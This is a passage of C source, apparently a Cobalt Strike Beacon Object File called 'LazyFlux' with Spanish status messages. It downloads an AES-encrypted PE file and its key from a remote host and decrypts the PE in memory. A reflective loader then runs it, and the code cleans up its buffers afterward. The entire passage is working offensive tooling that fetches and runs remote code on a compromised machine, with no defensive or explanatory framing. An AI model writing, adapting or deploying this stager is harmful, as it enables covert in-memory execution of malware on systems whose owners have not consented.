    pMultiByteToWideChar_fn(CP_UTF8, 0, key, -1, wkey, len);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Descargando PE cifrado\n");
    PE = GetData(whost, port, wpe, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!PE.data || PE.len == 0) goto cleanup;

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Descargando clave AES\n");
    keyData = GetData(whost, port, wkey, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!keyData.data || keyData.len == 0) goto cleanup;

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Desencriptando PE\n");
    DecryptAES((char*)PE.data, (DWORD*)&PE.len, (char*)keyData.data, (DWORD)keyData.len);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Cargando PE\n");
    PELoader((char*)PE.data, (DWORD)PE.len);

    BeaconPrintf(CALLBACK_OUTPUT, "[LazyFlux] Finalizado\n");

cleanup:
    if (whost) pVirtualFree_fn(whost, 0, MEM_RELEASE);
    if (wpe) pVirtualFree_fn(wpe, 0, MEM_RELEASE);
    if (wkey) pVirtualFree_fn(wkey, 0, MEM_RELEASE);
    if (PE.data) pVirtualFree_fn(PE.data, 0, MEM_RELEASE);
    if (keyData.data) pVirtualFree_fn(keyData.data, 0, MEM_RELEASE);
}
